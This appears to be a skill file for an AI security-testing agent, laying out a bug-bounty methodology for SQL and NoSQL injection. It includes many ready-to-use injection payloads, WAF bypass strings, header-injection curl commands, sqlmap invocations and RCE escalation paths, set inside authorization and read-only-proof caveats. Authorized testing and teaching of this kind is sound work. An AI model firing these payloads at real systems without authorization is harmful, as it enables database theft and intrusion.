---
name: hunt-sqli
description: 'Hunts SQL injection and NoSQL injection on web apps and APIs — any
  parameter that reaches a database: search, filter, sort, login, id-lookups, JSON
  bodies, headers (User-Agent/Referer/X-Forwarded-For), and cookies. Covers error-based,
  UNION-based, boolean-based blind, and time-based blind SQLi (MySQL SLEEP, Postgres
  pg_sleep, MSSQL WAITFOR DELAY), NoSQL injection (MongoDB $where/$regex/$ne/$gt,
  operator and array injection), modern ORM raw-fragment SQLi (Django JSONField
  CVE-2024-42005, Sequelize, Mongoose $where CVE-2024-53900), second-order and
  GraphQL-resolver injection, sqlmap automation, INFORMATION_SCHEMA dumping, and WAF
  bypasses (inline comments, case toggling, encoding, header-based injection). Use
  when testing a query/search/filter/id parameter, hunting SQLi or NoSQLi, confirming
  a blind injection with timing, or running sqlmap. Activates for ?q=/?id=/?sort=
  parameters, single-quote error probes, $gt/$ne JSON operators, and time-delay oracles.
  Synergy with Hannibal''s params_sqli dork category.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- SQLi
- NoSQLi
- injection
- MongoDB
- ORM-injection
- blind-sqli
- time-based
- union-based
- sqlmap
- WAF-bypass
- bug-bounty
- ATT&CK-T1190
- OWASP-A03
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- A03:2021-Injection
related_skills:
- hunt-idor
- hunt-xss
- hunt-ssrf
---
# Hunt: SQL & NoSQL Injection (SQLi / NoSQLi)

## When to Use

Use this skill when any user-controlled input could reach a database query — search, filter,
sort, login, ID lookups, API parameters, JSON bodies, HTTP headers, or cookies. SQL injection
(and its NoSQL cousin) directly threatens data confidentiality, integrity, and availability,
and on over-privileged DB users it escalates to RCE. Every parameter that crosses into a
backend query is a candidate.

Value is highest where a single injection exposes a large or sensitive dataset, or where the
DB connection is over-privileged. Priority targets:

- Multi-tenant SaaS with shared databases (one injection → all tenants' data)
- E-commerce / payment systems (PII, card data, transactions)
- Search / filter / sort / report endpoints (user input hard to parameterize)
- Analytics and email-tracking subdomains, and regional variants (`.cn`/`.co`/`.io`) on
  legacy stacks outside the primary WAF
- Third-party plugins on enterprise installs (WordPress/CMS extensions)
- Self-hosted internal tooling exposed externally (Airflow, GitLab, Jenkins) — often runs
  with DB-superuser credentials
- Node + MongoDB stacks (`$where`/`$regex`/`$ne` operator injection)

**Authorization:** only test in-scope targets under a written engagement. Injection — and
especially `sqlmap` with `--risk`/`--level` — can modify or destroy data and load the DB
server. Prefer read-only proofs; avoid stacked/destructive queries and `INTO OUTFILE` unless
the scope explicitly permits, and never exfiltrate real customer PII (prove with schema/version
or non-sensitive rows).

## Prerequisites

- Burp Suite (passive scan + Repeater) to capture every parameter, including headers/cookies.
- A response baseline: normal length, status, and timing for a clean request (your diff oracle).
- `sqlmap` for confirmation/automation once a candidate is identified.
- `curl` with `-w "%{time_total}"` for manual time-based detection.
- Tech-stack fingerprint (headers, errors, Wappalyzer) to pick MySQL vs Postgres vs MSSQL vs
  MongoDB payloads.

## The Evidence Gate (read first — non-negotiable)

**A SQLi/NoSQLi claim requires evidence of query control, not just an error or a guess.** A
200ms delta on a `SLEEP(10)` payload is noise, not blind SQLi.

**NOT confirmation:**
- An error-message *change* with no data extraction or controlled timing — often informational
  only (a WAF block or a generic 500).
- A single slow response — could be jitter, GC, or cold cache, not a completed delay.
- "The DB could be read" in the abstract, with no identified table/column.

**IS confirmation:**
- An extracted DB version/name via error or UNION.
- Statistically controlled timing — e.g. 5 trials at `SLEEP(0)` vs 5 at `SLEEP(10)` with
  non-overlapping ranges — or an OOB DNS callback carrying a unique marker.
- A row pulled from `information_schema.tables`, an auth bypass via boolean injection, or (for
  NoSQL) a login bypass / collection read.

**Workflow:** baseline → probe → on a hit, prove control (extract one fact or pin the timing
statistically) → only then claim. Retract on a lone error-string change.

## Workflow

### Step 1 — Enumerate every input vector
Passive-scan during normal use. Capture GET/POST params, JSON body fields, path segments,
cookies, and headers (`User-Agent`, `Referer`, `X-Forwarded-For` are stored-and-queried more
often than people expect). High-signal URL shapes:

```
/search?q=        /filter?category=     /sort?by=&order=
/report?start_date=&end_date=           /api/v1/items?id=
/index.php?id=    /gallery?album_id=     ?page=&limit=&offset=
```

### Step 2 — Fingerprint the backend
Headers/errors tell you which dialect to target: `X-Powered-By: PHP` → MySQL/Postgres;
`X-Powered-By: Express` + JSON bodies with nested objects → likely MongoDB. Verbose DB error
strings confirm both the engine and injectability.

### Step 3 — Error-based probes
Inject `'`, `"`, `` ` ``, `')`, `"))` and watch for DB errors, length changes, or HTTP 500:
```sql
'        ''        `        ')        "))
' OR '1'='1        ' OR 1=1--        " OR 1=1--        admin'--
```

### Step 4 — Boolean-based blind
Send true/false conditions and diff the responses:
```sql
' AND 1=1--      (true)
' AND 1=2--      (false)
1 AND (SELECT COUNT(*) FROM users) > 0--
' AND SUBSTRING(version(),1,1)='5'--
```

### Step 5 — Time-based blind (when nothing visibly differs)
```sql
-- MySQL
' AND SLEEP(5)--                1; SELECT SLEEP(5)--
-- PostgreSQL
'; SELECT pg_sleep(5)--         1 AND (SELECT 1 FROM pg_sleep(5))--
-- MSSQL
'; WAITFOR DELAY '0:0:5'--
```
```bash
# Baseline vs injected — repeat each 5x, require non-overlapping timing
curl -o /dev/null -s -w "%{time_total}\n" "https://target.com/search?q=test"
curl -o /dev/null -s -w "%{time_total}\n" "https://target.com/search?q=test'%20AND%20SLEEP(5)--"
```

### Step 6 — NoSQL (MongoDB)
Replace scalar values with operator objects, in JSON bodies and PHP-style array params:
```javascript
// JSON body — auth bypass / always-true
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"$where": "this.username == this.password"}
```
```
# Query-string array injection
username[$ne]=invalid&password[$ne]=invalid
username[$regex]=.*&password[$regex]=.*
```
ORM raw-operator bypass still reaches Mongo: attacker JSON forwarded into
`populate({match:{$where:"sleep(5000)||true"}})` (Mongoose `$where`) executes server-side JS.

### Step 7 — UNION-based extraction
Find the column count, then extract:
```sql
' ORDER BY 1--   ' ORDER BY 2--   ... (until error)
' UNION SELECT NULL,NULL--                                  (match column count)
' UNION SELECT 1,database(),3--
' UNION SELECT 1,group_concat(table_name),3
  FROM information_schema.tables WHERE table_schema=database()--
```

### Step 8 — Automate confirmation with sqlmap
```bash
sqlmap -u "https://target.com/search?q=test" --dbs --level=3 --risk=2 --batch
sqlmap -u "https://target.com/api/filter" --data="category=electronics&sort=price" --dbs --batch
sqlmap -u "https://target.com/admin/report" --cookie="session=TOKEN" --dbs --batch --level=5
```

### Step 9 — Escalate impact (scope permitting)
UNION/`INFORMATION_SCHEMA` schema dump; file read/write (`LOAD_FILE`, `INTO OUTFILE`) where
`FILE` is granted; stacked queries → RCE on over-privileged users (MSSQL `xp_cmdshell`,
Postgres `COPY ... FROM PROGRAM`). Document the Repeater request, sqlmap output, and a
non-sensitive proof row.

## Bypass Reference

When a WAF blocks obvious payloads:
```sql
-- Whitespace / comment        SELECT/**/username/**/FROM/**/users     SEL/**/ECT ...
                               SELECT%0Ausername%0AFROM%0Ausers        (newline/tab %09)
-- Case toggling               SeLeCt UsErNaMe FrOm UsErS
-- MySQL version comments      /*!50000SELECT*/ username FROM users
-- Encoding                    %27='   %2527=double-encoded '   ʼ (U+02BC) quote substitute
-- Logic-operator swap         ' || '1'='1     ' && '1'='1     UNION ALL SELECT
-- Function swap (SLEEP blocked) BENCHMARK(10000000,MD5(1))    GET_LOCK('a',5)
-- NoSQL unicode operator      {"username":{"$gt":""}}   {"username":{"$gt":""}}
```
Header-based injection to dodge URL-focused WAFs:
```bash
curl -H "X-Forwarded-For: 127.0.0.1' AND SLEEP(5)--" https://target.com/
curl -H "User-Agent: test' AND SLEEP(5)--"          https://target.com/
```
Authenticated-only injection: obtain a low-priv/trial account — WAFs frequently relax on
authenticated traffic, and internal tools (Airflow-class) ship weak authorization.

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** Demonstrate one of: extracted DB version/name; controlled
   5s+ delay confirmed by timing; a row from `information_schema`; an auth bypass; or (NoSQL) a
   login bypass / collection read. An error-string change alone may be informational only.
2. **What does the victim lose?** Identify the specific data at risk — PII, credentials/session
   tokens, business records — not a generic "the database could be read."
3. **Reproducible in 10 minutes from scratch?** A single curl/Repeater request or sqlmap
   invocation that triggers consistently, no reliance on expiring session state, and steps a
   triage engineer can follow unaided. Document any prerequisite (account, timing) explicitly.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Boolean-based blind** | Infer data by diffing responses to true vs false injected conditions |
| **Time-based blind** | Infer data via a controlled delay (`SLEEP`/`pg_sleep`/`WAITFOR`) when output is hidden |
| **UNION-based** | Append attacker-controlled `SELECT` columns to the original query's result set |
| **NoSQLi operator injection** | Replace a scalar with `$gt`/`$ne`/`$regex`/`$where` to alter Mongo query logic |
| **ORM raw-fragment SQLi** | Injection through an ORM path that forwards unescaped input (Django JSONField, Mongoose `$where`) |
| **Second-order** | Payload stored on one request, executed when a later query renders the stored value |

## Tools & Systems

- **sqlmap** — confirmation and automated extraction; tune `--level`/`--risk` to scope
- **Burp Suite** — capture every vector (params, headers, cookies, JSON) and diff responses
- **curl `-w %{time_total}`** — manual time-based oracle with repeat trials
- **interactsh / Collaborator** — OOB DNS confirmation for fully blind injections

## Common Pitfalls

- **Calling an error change "SQLi."** No data extraction and no controlled timing ⇒ likely
  informational; require a concrete proof (see the Evidence Gate).
- **Trusting a single slow response.** Network jitter mimics a delay — repeat trials and require
  non-overlapping timing or an OOB callback.
- **"We use MongoDB, so no injection."** NoSQL operator/`$where` injection is the same logic in
  different syntax — test `$gt`/`$ne`/`$regex` explicitly.
- **Skipping headers and ORDER BY.** `User-Agent`/`Referer` and unparameterizable `ORDER BY`/
  `GROUP BY` clauses are classic injection points developers forget.
- **Running destructive sqlmap on prod.** High `--risk` can write/drop — keep proofs read-only
  unless scope says otherwise.

## Related Skills & Chains

- **hunt-idor** — once SQLi reads the users table you hold the IDs/UUIDs to drive IDOR at
  scale: blind-extract `users.uuid` → feed `/api/users/{uuid}/profile` → confirmed mass IDOR.
- **hunt-xss** — second-order injection and stored-then-rendered fields overlap; a SQLi that
  writes into a rendered field can plant stored XSS.
- **hunt-ssrf** — internal Redis/Memcached reachable via SSRF are unauthenticated; a SQLi that
  reaches `COPY FROM PROGRAM`/`xp_cmdshell` is itself an RCE primitive.
- Pairs with Hannibal's dork `params_sqli` category: dorks surface candidate `?id=`/`?q=`
  parameters; this skill confirms and exploits them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures (incl. CVE-2021-22911, CVE-2024-42005, CVE-2024-53900); see the source repo for
the full report citations.*
